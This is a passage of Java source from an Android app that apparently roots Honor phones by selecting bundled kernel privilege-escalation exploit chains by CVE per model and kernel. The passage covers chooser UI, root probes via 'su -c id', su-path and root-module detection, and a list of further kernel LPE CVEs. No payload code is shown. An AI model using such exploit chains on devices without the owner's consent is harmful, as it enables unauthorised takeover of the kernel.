                p.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                OutputStream os = p.getOutputStream();
                os.write(body.getBytes(StandardCharsets.UTF_8));
                os.close();
                int code = p.getResponseCode();
                if (code == 200 || code == 201) { p.disconnect(); return "OK"; }
                String err = readHttpError(p);
                p.disconnect();
                if (code != 409 && code != 422) return "HTTP " + code + " " + err;
            } catch (Throwable t) {
                if (g != null) { try { g.disconnect(); } catch (Throwable ignored) {} }
                return "failed: " + t;
            }
        }
        return "conflict";
    }

    private static String rateShort(int[] stats) {
        if (stats == null || stats.length < 2 || stats[0] <= 0) return "—";
        return Math.round(stats[1] * 100f / stats[0]) + "%";
    }

    private int[] localStatsForTarget() {
        if (targetKernelRelease != null && targetKernelRelease.equals(currentKernel())) {
            return loadRootStats();
        }
        return null;
    }

    private void refreshQuickRate() {
        if (quickModelRate == null) return;
        int[] stats = localStatsForTarget();
        if (stats != null && stats.length >= 2 && stats[0] > 0) {
            quickModelRate.setText(tr(
                    "仓库成功率：" + Math.round(stats[1] * 100f / stats[0]) + "%",
                    "Repo success rate: " + Math.round(stats[1] * 100f / stats[0]) + "%"));
        } else {
            quickModelRate.setText(tr("仓库成功率：—", "Repo success rate: —"));
        }
        equalizeQuickCards();
    }

    private void refreshRootStatsCard() {
        refreshQuickRate();
    }

    private void probeRootState() {
        if (rootProbeRunning) return;
        if (successHero != null && successHero.getVisibility() == View.VISIBLE) return;
        if (execDialog != null) return;
        long now = SystemClock.elapsedRealtime();
        if (now - lastRootProbeTime < 4000) return;
        lastRootProbeTime = now;
        rootProbeRunning = true;
        new Thread(new Runnable() {
            public void run() {
                boolean rooted = false;
                boolean module = false;
                boolean direct = false;
                boolean viaShell = false;
                boolean viaAdb = false;
                try {
                    module = rootModuleLoadedNow();
                    if (!Shell.isUsb() && Shell.ready()) {
                        String id = Shell.exec("su -c id 2>&1");
                        viaShell = id.contains("uid=0");
                    }
                    if (!viaShell) {
                        viaAdb = checkRootViaLocalAdb();
                    }
                    if (!viaShell && !viaAdb) {
                        direct = directSuRoot();
                    }
                    rooted = direct || viaShell || viaAdb;
                } catch (Throwable ignored) {}
                rootProbeRunning = false;
                if (rooted) {
                    ui.post(new Runnable() {
                        public void run() {
                            showRootSuccessHero();
                        }
                    });
                }
                refreshSelinuxStatus();
            }
        }).start();
    }

    private boolean checkRootViaLocalAdb() {
        if (!LocalAdb.isConnected()) {
            long now = SystemClock.elapsedRealtime();
            if (now - lastLocalAdbProbeTime < 30000) return false;
            lastLocalAdbProbeTime = now;
            SharedPreferences sp = getSharedPreferences("temp_root", Context.MODE_PRIVATE);
            String host = currentWifiIPv4();
            String portText = sp.getString("adb_connect_port", "5555");
            int port;
            try {
                port = Integer.parseInt(portText);
            } catch (Throwable t) {
                port = 5555;
            }
            try {
                if (!LocalAdb.connect(host, port)) return false;
            } catch (Throwable t) {
                return false;
            }
        }
        if (!LocalAdb.isConnected()) return false;
        return LocalAdb.exec("su -c id 2>&1").contains("uid=0");
    }

    private static boolean rootModuleLoadedNow() {
        String[] suPaths = {
                "/system/bin/su", "/system/xbin/su", "/sbin/su",
                "/su/bin/su", "/magisk/.core/bin/su"
        };
        for (String path : suPaths) {
            try {
                if (new File(path).exists()) return true;
            } catch (Throwable ignored) {}
        }
        String[] moduleDirs = {
                "kernelsu", "kernelsu_lkm", "ksu", "sukisu", "apatch", "magisk"
        };
        for (String module : moduleDirs) {
            try {
                if (new File("/sys/module/" + module).exists()) return true;
            } catch (Throwable ignored) {}
        }
        try {
            BufferedReader r = new BufferedReader(new InputStreamReader(
                    new FileInputStream("/proc/modules"), "UTF-8"));
            try {
                String line;
                while ((line = r.readLine()) != null) {
                    String name = line.trim().split("\\s+")[0]
                            .toLowerCase(Locale.ROOT);
                    if (name.contains("kernelsu") || name.contains("ksu")
                            || name.contains("sukisu") || name.contains("apatch")
                            || name.contains("magisk")) {
                        return true;
                    }
                }
            } finally {
                r.close();
            }
        } catch (Throwable ignored) {}
        return false;
    }

    private static boolean directSuRoot() {
        Process p = null;
        try {
            p = new ProcessBuilder("su", "-c", "id")
                    .redirectErrorStream(true)
                    .start();
            if (!p.waitFor(15, TimeUnit.SECONDS)) {
                p.destroy();
                return false;
            }
            BufferedReader r = new BufferedReader(new InputStreamReader(
                    p.getInputStream(), "UTF-8"));
            try {
                String line;
                while ((line = r.readLine()) != null) {
                    if (line.contains("uid=0")) return true;
                }
            } finally {
                r.close();
            }
        } catch (Throwable ignored) {
            if (p != null) p.destroy();
        }
        return false;
    }

    private void restoreRootSuccessHero() {
        String saved = getSharedPreferences("temp_root", Context.MODE_PRIVATE)
                .getString("root_success_boot", "");
        String now = readBootId();
        if (!saved.isEmpty() && saved.equals(now)) {
            if (successHero != null) successHero.setVisibility(View.VISIBLE);
            setStatusCard(tr("Root 已就绪", "Root ready"),
                    tr("复用本次启动已加载的模块", "Reuse the module loaded during this boot"),
                    tr("已提权", "Rooted"), C_ACCENT, 100);
        }
    }

    private static final String[] MODEL_SERIES_ORDER = {
            "WIN", "V Purse", "Magic", "数字", "Play", "畅玩", "X", "GT", "Power", "其他"
    };

    private static String seriesKeyForModel(String name) {
        if (name == null) return "其他";
        String n = name.trim();
        if (n.startsWith("荣耀平板")) return "其他";
        if (n.contains("WIN")) return "WIN";
        String lower = n.toLowerCase();
        if (lower.contains("v purse") || lower.contains("vpurse")) return "V Purse";
        if (n.contains("Magic")) return "Magic";
        if (n.contains("Play")) return "Play";
        if (n.contains("畅玩")) return "畅玩";
        if (n.matches("荣耀\\s*X.*")) return "X";
        if (n.matches("荣耀\\s*[0-9].*")) return "数字";
        if (n.contains("GT")) return "GT";
        if (n.contains("Power")) return "Power";
        return "其他";
    }

    private static String seriesLabel(String key) {
        if ("WIN".equals(key)) return "WIN 系列";
        if ("V Purse".equals(key)) return "V Purse 系列";
        if ("Magic".equals(key)) return "Magic 系列";
        if ("数字".equals(key)) return "数字系列";
        if ("Play".equals(key)) return "Play 系列";
        if ("畅玩".equals(key)) return "畅玩系列";
        if ("X".equals(key)) return "X 系列";
        if ("GT".equals(key)) return "GT 系列";
        if ("Power".equals(key)) return "Power 系列";
        return "其他";
    }

    private void showModelChooser() {
        showModelChooser(false);
    }

    private void showModelChooser(final boolean kernelMode) {
        showModelChooser(kernelMode, false);
    }

    private void showModelChooser(final boolean kernelMode,
                                  final boolean vulnerabilityView) {
        final List<String> names = new ArrayList<>();
        for (String[] r : MODEL_VERSIONS) {
            if (!names.contains(r[0])) names.add(r[0]);
        }
        final Dialog[] holder = new Dialog[1];
        LinearLayout rows = new LinearLayout(this);
        rows.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        rows.setPadding(p, dp(4), p, dp(8));

        LinearLayout tabs = new LinearLayout(this);
        tabs.setOrientation(LinearLayout.HORIZONTAL);
        Button modelTab = makeButton(tr("品牌型号", "Models"),
                kernelMode ? C_BTN : C_ACCENT,
                kernelMode ? C_TEXT : C_ACCENT_FG);
        Button kernelTab = makeButton(tr("内核", "Kernels"),
                kernelMode ? C_ACCENT : C_BTN,
                kernelMode ? C_ACCENT_FG : C_TEXT);
        modelTab.setTextSize(12);
        kernelTab.setTextSize(12);
        modelTab.setPadding(dp(10), dp(9), dp(10), dp(9));
        kernelTab.setPadding(dp(10), dp(9), dp(10), dp(9));
        modelTab.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
                showModelChooser(false);
            }
        });
        kernelTab.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
                showModelChooser(true, false);
            }
        });
        LinearLayout.LayoutParams tabLp1 = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        tabLp1.rightMargin = dp(4);
        tabs.addView(modelTab, tabLp1);
        LinearLayout.LayoutParams tabLp2 = new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
        tabLp2.leftMargin = dp(4);
        tabs.addView(kernelTab, tabLp2);
        LinearLayout.LayoutParams tabRowLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        tabRowLp.bottomMargin = dp(8);
        rows.addView(tabs, tabRowLp);
        addSelectorRow(rows, false,
                tr("适配手机", "Self-adapt"),
                tr("提取当前机型镜像、生成适配资料、打开本机镜像文件",
                        "Extract this device's images, generate adaptation data, "
                                + "and open device image files"),
                C_ACCENT, null, C_MUTED, "",
                new View.OnClickListener() {
                    public void onClick(View v) {
                        if (holder[0] != null) holder[0].dismiss();
                        showAdaptDialog();
                    }
                });

        if (kernelMode) {
            LinearLayout viewTabs = new LinearLayout(this);
            viewTabs.setOrientation(LinearLayout.HORIZONTAL);
            Button kernelSubTab = makeButton(tr("内核列表", "Kernels"),
                    vulnerabilityView ? C_BTN : C_ACCENT,
                    vulnerabilityView ? C_TEXT : C_ACCENT_FG);
            Button vulnSubTab = makeButton(tr("按漏洞查看", "By vulnerability"),
                    vulnerabilityView ? C_ACCENT : C_BTN,
                    vulnerabilityView ? C_ACCENT_FG : C_TEXT);
            kernelSubTab.setTextSize(11);
            vulnSubTab.setTextSize(11);
            kernelSubTab.setPadding(dp(8), dp(8), dp(8), dp(8));
            vulnSubTab.setPadding(dp(8), dp(8), dp(8), dp(8));
            kernelSubTab.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    if (holder[0] != null) holder[0].dismiss();
                    showModelChooser(true, false);
                }
            });
            vulnSubTab.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) {
                    if (holder[0] != null) holder[0].dismiss();
                    if (!vulnerabilityView) vulnerabilityViewChain = null;
                    showModelChooser(true, true);
                }
            });
            LinearLayout.LayoutParams vtl1 = new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            vtl1.rightMargin = dp(4);
            viewTabs.addView(kernelSubTab, vtl1);
            LinearLayout.LayoutParams vtl2 = new LinearLayout.LayoutParams(0,
                    LinearLayout.LayoutParams.WRAP_CONTENT, 1f);
            vtl2.leftMargin = dp(4);
            viewTabs.addView(vulnSubTab, vtl2);
            LinearLayout.LayoutParams vtlp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            vtlp.bottomMargin = dp(8);
            rows.addView(viewTabs, vtlp);
        }

        if (!kernelMode) {
            String currentModelCode = Build.MODEL == null ? "" : Build.MODEL.trim();
            boolean currentModelListed = false;
            for (String[] r : MODEL_VERSIONS) {
                if (currentModelCode.equals(r[1]) || currentModelCode.equals(r[0])) {
                    currentModelListed = true;
                    break;
                }
            }
            if (!currentModelListed && !currentModelCode.isEmpty()) {
                final String release = currentKernel();
                final String shortCode = shortCodeForRelease(release);
                final String entryName = tr("当前设备（", "This device (")
                        + currentModelCode + "）";
                addSelectorRow(rows, targetModelCode != null
                                && targetModelCode.equals(currentModelCode),
                        entryName,
                        tr("自动使用本机内核；未收录机型通过“适配手机”生成资料",
                                "Uses this device's kernel; generate adaptation data via "
                                        + "Self-adapt for unlisted models"),
                        supportsKernel(CHAIN_99491, release)
                                || supportsKernel(CHAIN_98260, release)
                                || supportsKernel(CHAIN_53361, release)
                                || supportsKernel(CHAIN_143204, release)
                                || supportsKernel(CHAIN_43499, release)
                                ? C_ACCENT : C_RED,
                        release, C_MUTED, "",
                        new View.OnClickListener() {
                            public void onClick(View v) {
                                if (holder[0] != null) holder[0].dismiss();
                                applyKernelTarget(currentModelCode, Build.DEVICE,
                                        shortCode, release);
                            }
                        });
            }
            for (String series : MODEL_SERIES_ORDER) {
                final List<String> group = new ArrayList<>();
                for (String name : names) {
                    if (series.equals(seriesKeyForModel(name))) group.add(name);
                }
                if (group.isEmpty()) continue;
                addSection(rows, seriesLabel(series));
                for (String name : group) {
                    final String modelName = name;
                    boolean selected = name.equals(targetModelName);
                    String code = "";
                    int count = 0;
                    for (String[] r : MODEL_VERSIONS) {
                        if (!r[0].equals(name)) continue;
                        if (code.isEmpty()) code = r[1];
                        count++;
                    }
                    String modelSubtitle = code + " · " + count + " "
                            + tr("个内核版本", "kernel versions");
                    int[] stats = null;
                    if (name.equals(targetModelName)) {
                        int[] local = loadRootStats();
                        if (local[0] > 0) stats = local;
                    }
                    modelSubtitle += "\n" + tr("仓库成功率：", "Repo success rate: ")
                            + ((stats != null && stats.length >= 2 && stats[0] > 0)
                            ? rateShort(stats) : "—");
                    addSelectorRow(rows, selected, name, modelSubtitle,
                            C_TEXT, null, C_MUTED,
                            selected ? tr("当前目标", "Selected") : "",
                            new View.OnClickListener() {
                                public void onClick(View v) {
                                    if (holder[0] != null) holder[0].dismiss();
                                    showKernelChooser(modelName);
                                }
                            });
                }
            }
        } else if (!vulnerabilityView) {
            String actual = currentKernel();
            for (String[] k : kernelsSortedDesc()) {
                final String release = k[0];
                String version = kernelVersionForRelease(release);
                String[] mapped = firstModelEntryForRelease(release);
                String shortCode = mapped != null ? mapped[2] : shortCodeForRelease(release);
                String status = kernelStatus(release);
                String chains = chainListForKernel(release);
                boolean hasChains = !chains.isEmpty();
                boolean selected = release.equals(targetKernelRelease);
                boolean currentDevice = release.equals(actual);
                int[] stats = null;
                if (currentDevice) {
                    int[] local = loadRootStats();
                    if (local[0] > 0) stats = local;
                }
                String noChainText = "需本机适配".equals(status)
                        ? tr("需用「适配手机」生成本机 profile / ko-syms",
                                "Use Self-adapt to generate profile / ko-syms")
                        : tr("未内置载荷", "no bundled payload");
                String subtitle = trStatus(status) + " · "
                        + (hasChains ? tr("支持 ", "chains ") + chains : noChainText)
                        + "\n" + tr("仓库成功率：", "Repo success rate: ")
                        + ((stats != null && stats.length >= 2 && stats[0] > 0)
                        ? rateShort(stats) : "—");
                String badge = selected && currentDevice ? tr("当前", "Current")
                        : selected ? tr("当前目标", "Selected")
                        : currentDevice ? tr("当前设备", "Device") : "";
                final String modelName;
                final String modelCode;
                if (mapped != null) {
                    modelName = mapped[0];
                    modelCode = mapped[1];
                } else {
                    modelName = tr("当前设备", "Current device");
                    modelCode = Build.MODEL;
                }
                addSelectorRow(rows, selected,
                        version + (mapped == null ? "" : " · " + shortCode),
                        subtitle,
                        hasChains ? C_ACCENT : C_RED, release, C_MUTED, badge,
                        new View.OnClickListener() {
                            public void onClick(View v) {
                                if (holder[0] != null) holder[0].dismiss();
                                applyKernelTarget(modelName, modelCode, shortCode, release);
                            }
                        });
            }
        } else {
            addNote(rows, tr("当前使用：" + cveIdForChain(selectedChain),
                    "Active: " + cveIdForChain(selectedChain)));
            final String[] chains = {CHAIN_99491, CHAIN_98260, CHAIN_53361, CHAIN_143204, CHAIN_43499};
            final String expanded = vulnerabilityViewChain;
            for (int i = 0; i < chains.length; i++) {
                final String chain = chains[i];
                final boolean open = chain.equals(expanded);
                String tag;
                if (CHAIN_99491.equals(chain)) {
                    tag = tr("主链 · 公开 " + CVE_DATE_99491,
                            "Main · published " + CVE_DATE_99491);
                } else if (CHAIN_98260.equals(chain)) {
                    tag = tr("备用 · 公开 " + CVE_DATE_98260,
                            "Fallback · published " + CVE_DATE_98260);
                } else if (CHAIN_53361.equals(chain)) {
                    tag = tr("备用 · 公开 " + CVE_DATE_53361,
                            "Fallback · published " + CVE_DATE_53361);
                } else if (CHAIN_143204.equals(chain)) {
                    tag = tr("已验证 · 荣耀 6.12.81 / 90 GT 5.15.194（实验）/ g142",
                            "Verified · Honor 6.12.81 / 90 GT 5.15.194 (experimental) / g142");
                } else {
                    tag = tr("GhostLock · 荣耀 90（5.10.236）",
                            "GhostLock · Honor 90 (5.10.236)");
                }
                addSelectorRow(rows, open, cveIdForChain(chain), tag,
                        C_MUTED, "", C_MUTED, open ? "▾" : "▸",
                        new View.OnClickListener() {
                            public void onClick(View v) {
                                if (holder[0] != null) holder[0].dismiss();
                                vulnerabilityViewChain = open ? null : chain;
                                showModelChooser(true, true);
                            }
                        });
                if (!open) continue;
                int supported = 0;
                for (String[] k : kernelsSortedDesc()) {
                    if (!supportsKernel(chain, k[0])) continue;
                    addVulnerabilityKernelRow(rows, k[0]);
                    supported++;
                }
                if (supported == 0) {
                    addNote(rows, tr("暂无支持内核", "No supported kernels"));
                } else {
                    addNote(rows, tr("共支持 " + supported + " 个内核版本",
                            supported + " kernel versions supported"));
                }
                if (!chain.equals(selectedChain)) {
                    Button use = makeButton(tr("设为当前漏洞链",
                                    "Use this vulnerability chain"),
                            C_ACCENT, C_ACCENT_FG);
                    use.setOnClickListener(new View.OnClickListener() {
                        public void onClick(View v) {
                            if (holder[0] != null) holder[0].dismiss();
                            selectChain(chain);
                        }
                    });
                    rows.addView(use, dialogButtonParams());
                }
            }
            addSection(rows, tr("研究候补（未接入）", "Research candidates (not integrated)"));
            addNote(rows, tr(
                    "以下为公开研究/公告中的 Linux 内核本地提权候补，均未内置载荷，"
                            + "需单独适配移植后才能使用；仅作跟踪记录。\n"
                            + "· CVE-2026-46242（Bad Epoll，epoll 等待队列 UAF，公开披露影响 Android GKI）\n"
                            + "· CVE-2025-39881（kernfs poll UAF）\n"
                            + "· CVE-2026-31431 / -43284 / -43500（Linux 内核本地提权研究）\n"
                            + "来源：Android 安全公告与公开内核安全研究。",
                    "Publicly documented Linux kernel LPE candidates. None of these is "
                            + "bundled; each requires a dedicated port before use.\n"
                            + "- CVE-2026-46242 (Bad Epoll, epoll wait-queue UAF, publicly "
                            + "reported to affect Android GKI)\n"
                            + "- CVE-2025-39881 (kernfs poll UAF)\n"
                            + "- CVE-2026-31431 / -43284 / -43500 (Linux kernel local root "
                            + "research)\n"
                            + "Sources: Android security bulletins and public kernel "
                            + "security research."));
        }
        showChoiceDialog(
                tr("机型 / 内核", "MODEL / KERNEL"),
                tr("选择机型 / 内核", "Choose model / kernel"),
                tr("当前目标：", "Current target: ") + targetModelName + " / "
                        + kernelVersionForRelease(targetKernelRelease),
                rows, tr("取消", "Cancel"), holder, null);
    }

    private static String shortCodeForRelease(String release) {
        if (release == null) return "";
        int idx = release.indexOf("-g");
        if (idx < 0) return "";
        int end = idx + 2;
        while (end < release.length() && end < idx + 8) {
            char c = release.charAt(end);
            if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f'))) break;
            end++;
        }
        return end > idx + 2 ? release.substring(idx + 1, end) : "";
    }

    private static String[] firstModelEntryForRelease(String release) {
        for (String[] r : MODEL_VERSIONS) {
            if (kernelReleaseForShort(r[2]).equals(release)) return r;
        }
        return null;
    }

    private void showKernelChooser(final String modelName) {
        final List<String[]> pairs = new ArrayList<>();
        for (String[] r : MODEL_VERSIONS) {
            if (!r[0].equals(modelName)) continue;
            pairs.add(new String[]{r[2], kernelReleaseForShort(r[2])});
        }
        java.util.Collections.sort(pairs, new java.util.Comparator<String[]>() {
            public int compare(String[] x, String[] y) {
                return compareKernelVersionDesc(x[1], y[1]);
            }
        });
        final Dialog[] holder = new Dialog[1];
        LinearLayout rows = new LinearLayout(this);
        rows.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        rows.setPadding(p, dp(4), p, dp(8));
        String actual = currentKernel();
        for (int i = 0; i < pairs.size(); i++) {
            final String shortCode = pairs.get(i)[0];
            String release = pairs.get(i)[1];
            String status = kernelStatus(release);
            String chains = chainListForKernel(release);
            String version = kernelVersionForRelease(release);
            int sameVersion = 0;
            for (String[] p2 : pairs) {
                if (kernelVersionForRelease(p2[1]).equals(version)) sameVersion++;
            }
            String rowTitle = sameVersion > 1 ? version + " · " + shortCode : version;
            boolean selected = shortCode.equals(targetKernelShort)
                    && modelName.equals(targetModelName);
            boolean currentDevice = release.equals(actual);
            boolean hasChains = !chains.isEmpty();
            String subtitle = trStatus(status) + " · "
                    + (hasChains ? tr("支持 ", "chains ") + chains
                    : tr("未内置载荷", "no bundled payload"));
            int[] stats = null;
            if (currentDevice) {
                int[] local = loadRootStats();
                if (local[0] > 0) stats = local;
            }
            subtitle += "\n" + tr("仓库成功率：", "Repo success rate: ")
                    + ((stats != null && stats.length >= 2 && stats[0] > 0)
                    ? rateShort(stats) : "—");
            String badge;
            if (selected && currentDevice) badge = tr("当前", "Current");
            else if (selected) badge = tr("当前目标", "Selected");
            else if (currentDevice) badge = tr("当前设备", "Device");
            else badge = "";
            addSelectorRow(rows, selected, rowTitle, subtitle,
                    hasChains ? C_ACCENT : C_RED, release, C_MUTED, badge,
                    new View.OnClickListener() {
                        public void onClick(View v) {
                            if (holder[0] != null) holder[0].dismiss();
                            applyKernelSelection(modelName, shortCode);
                        }
                    });
        }
        showChoiceDialog(
                tr("内核版本", "KERNEL"),
                modelName,
                tr("选择后会自动检查 Shizuku", "Shizuku is checked after selection"),
                rows, tr("返回机型", "Back to models"), holder,
                new Runnable() {
                    public void run() {
                        showModelChooser();
                    }
                });
    }

    private void applyKernelSelection(final String modelName, final String shortCode) {
        String release = kernelReleaseForShort(shortCode);
        String code = "";
        for (String[] r : MODEL_VERSIONS) {
            if (r[0].equals(modelName) && r[2].equals(shortCode)) {
                code = r[1];
                break;
            }
        }
        applyKernelTarget(modelName, code, shortCode, release);
    }

    private void applyKernelTarget(final String modelName, final String code,
                                   final String shortCode, final String release) {
        if (release == null || release.isEmpty()) return;
        targetModelName = modelName;
        targetModelCode = code;
        targetKernelShort = shortCode;
        targetKernelRelease = release;
        String preferred = preferredChainForKernel(release);
        if (preferred != null) {
            selectedChain = preferred;
            getSharedPreferences("temp_root", Context.MODE_PRIVATE).edit()
                    .putString("chain", selectedChain).apply();
            refreshChainRows();
        }
        saveTargetSelection();
        updateQuickModel();
        updateChannelButtons();
        append("\n[*] " + tr("已选择机型", "Selected model") + ": "
                + modelName + " / " + kernelVersionForRelease(release) + "\n");
        String message;
        if (preferred == null) {
            message = tr("该版本未内置载荷；正在检查 Shizuku",
                    "No bundled payload for this version; checking Shizuku");
        } else if (!release.equals(currentKernel())) {
            message = tr("所选版本与当前内核不一致；正在检查 Shizuku",
                    "Selected version does not match current kernel; checking Shizuku");
        } else {
            message = tr("已选择，正在检查 Shizuku",
                    "Selected; checking Shizuku");
        }
        Toast.makeText(MainActivity.this, message, Toast.LENGTH_SHORT).show();
        check();
    }

    private void addSelectorRow(LinearLayout parent, boolean selected,
                                String title, String subtitle, int subtitleColor,
                                String footer, int footerColor, String badge,
                                View.OnClickListener click) {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setBackground(selectorRowBackground(selected));
        int p = dp(14);
        row.setPadding(p, dp(12), dp(12), dp(12));
        row.setClickable(true);
        row.setFocusable(true);

        View dot = new View(this);
        dot.setBackground(dotIndicator(selected ? C_ACCENT : C_MUTED));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(7), dp(7));
        dlp.rightMargin = dp(11);
        row.addView(dot, dlp);

        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(selected ? C_ACCENT : C_TEXT);
        titleView.setTextSize(14);
        titleView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        col.addView(titleView);
        TextView subtitleView = new TextView(this);
        subtitleView.setText(subtitle);
        subtitleView.setTextColor(subtitleColor);
        subtitleView.setTextSize(10);
        subtitleView.setLineSpacing(0f, 1.15f);
        subtitleView.setPadding(0, dp(3), 0, 0);
        col.addView(subtitleView);
        if (footer != null && !footer.isEmpty()) {
            TextView footerText = new TextView(this);
            footerText.setText(footer);
            footerText.setTextColor(footerColor);
            footerText.setTextSize(9);
            footerText.setTypeface(Typeface.MONOSPACE);
            footerText.setLineSpacing(0f, 1.12f);
            footerText.setPadding(0, dp(4), 0, 0);
            col.addView(footerText);
        }
        row.addView(col);

        if (badge != null && !badge.isEmpty()) {
            TextView badgeView = new TextView(this);
            badgeView.setText(badge);
            badgeView.setTextColor(selected ? C_ACCENT : C_MUTED);
            badgeView.setTextSize(9);
            badgeView.setPadding(dp(8), 0, dp(4), 0);
            row.addView(badgeView);
        }
        TextView arrow = new TextView(this);
        arrow.setText("›");
        arrow.setTextColor(C_MUTED);
        arrow.setTextSize(20);
        row.addView(arrow);

        row.setOnClickListener(click);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.bottomMargin = dp(8);
        parent.addView(row, lp);
    }

    private Drawable selectorRowBackground(boolean selected) {
        StateListDrawable states = new StateListDrawable();
        states.addState(new int[]{android.R.attr.state_pressed},
                rounded(C_ROW_CURRENT, C_ACCENT_DIM, 16));
        states.addState(new int[0],
                rounded(selected ? C_ROW_CURRENT : C_ROW,
                        selected ? C_ACCENT_DIM : C_STROKE, 16));
        return states;
    }

    private void showChoiceDialog(String kicker, String title, String subtitle,
                                  LinearLayout rows, String footerLabel,
                                  final Dialog[] holder, final Runnable footerAction) {
        showCardDialog(kicker, title, subtitle, rows, tr("点击一项选择", "Tap an item"),
                footerLabel, holder, footerAction, 0.58f);
    }

    private void showCardDialog(String kicker, String title, String subtitle,
                                LinearLayout content, String footerHint, String footerLabel,
                                final Dialog[] holder, final Runnable footerAction,
                                float maxFraction) {
        Dialog dialog = new Dialog(this);
        dialog.requestWindowFeature(Window.FEATURE_NO_TITLE);
        dialog.setCancelable(true);
        dialog.setCanceledOnTouchOutside(true);

        FrameLayout overlay = new FrameLayout(this);
        overlay.setBackgroundColor(Color.parseColor("#B8000000"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(cardBackground());
        card.setPadding(0, dp(18), 0, 0);
        card.setClickable(true);
        card.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {}
        });

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);
        header.setPadding(dp(20), 0, dp(14), dp(8));
        LinearLayout titleCol = new LinearLayout(this);
        titleCol.setOrientation(LinearLayout.VERTICAL);
        titleCol.setLayoutParams(new LinearLayout.LayoutParams(
                0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        TextView kickerView = new TextView(this);
        kickerView.setText(kicker);
        kickerView.setTextColor(C_ACCENT);
        kickerView.setTextSize(9);
        kickerView.setLetterSpacing(0.14f);
        kickerView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        titleCol.addView(kickerView);
        TextView titleView = new TextView(this);
        titleView.setText(title);
        titleView.setTextColor(C_TEXT);
        titleView.setTextSize(24);
        titleView.setTypeface(Typeface.create("sans-serif-light", Typeface.NORMAL));
        titleView.setPadding(0, dp(2), 0, 0);
        titleCol.addView(titleView);
        if (subtitle != null && !subtitle.isEmpty()) {
            TextView subtitleView = new TextView(this);
            subtitleView.setText(subtitle);
            subtitleView.setTextColor(C_MUTED);
            subtitleView.setTextSize(10);
            subtitleView.setLineSpacing(0f, 1.15f);
            subtitleView.setPadding(0, dp(3), 0, 0);
            titleCol.addView(subtitleView);
        }
        header.addView(titleCol);
        final Button close = makeIconButton("×");
        close.setTextSize(22);
        close.setContentDescription(tr("关闭", "Close"));
        close.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });
        header.addView(close, new LinearLayout.LayoutParams(dp(38), dp(38)));
        card.addView(header);

        ScrollView sc = new ScrollView(this);
        sc.setVerticalScrollBarEnabled(false);
        int screenW = getResources().getDisplayMetrics().widthPixels;
        int screenH = getResources().getDisplayMetrics().heightPixels;
        int cardW = screenW - dp(32);
        content.measure(android.view.View.MeasureSpec.makeMeasureSpec(
                        cardW, android.view.View.MeasureSpec.EXACTLY),
                android.view.View.MeasureSpec.makeMeasureSpec(
                        0, android.view.View.MeasureSpec.UNSPECIFIED));
        int contentH = content.getMeasuredHeight();
        int maxH = (int) (screenH * maxFraction);
        sc.addView(content, new ScrollView.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        sc.setLayoutParams(new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, Math.min(contentH, maxH)));
        card.addView(sc);
        content.addOnLayoutChangeListener(new View.OnLayoutChangeListener() {
            public void onLayoutChange(View v, int left, int top, int right, int bottom,
                                       int oldLeft, int oldTop, int oldRight, int oldBottom) {
                int h = bottom - top;
                if (h <= 0) return;
                int want = Math.min(h, maxH);
                LinearLayout.LayoutParams lp =
                        (LinearLayout.LayoutParams) sc.getLayoutParams();
                if (lp.height != want) {
                    lp.height = want;
                    sc.setLayoutParams(lp);
                }
            }
        });

        if ((footerHint != null && !footerHint.isEmpty())
                || (footerLabel != null && !footerLabel.isEmpty())) {
            View footerLine = new View(this);
            footerLine.setBackgroundColor(C_STROKE);
            card.addView(footerLine, new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT, dp(1)));
            LinearLayout footer = new LinearLayout(this);
            footer.setGravity(Gravity.CENTER_VERTICAL);
            footer.setPadding(dp(20), dp(9), dp(18), dp(9));
            TextView hint = new TextView(this);
            hint.setText(footerHint == null ? "" : footerHint);
            hint.setTextColor(C_MUTED);
            hint.setTextSize(10);
            footer.addView(hint, new LinearLayout.LayoutParams(
                    0, LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
            if (footerLabel != null && !footerLabel.isEmpty()) {
                TextView action = new TextView(this);
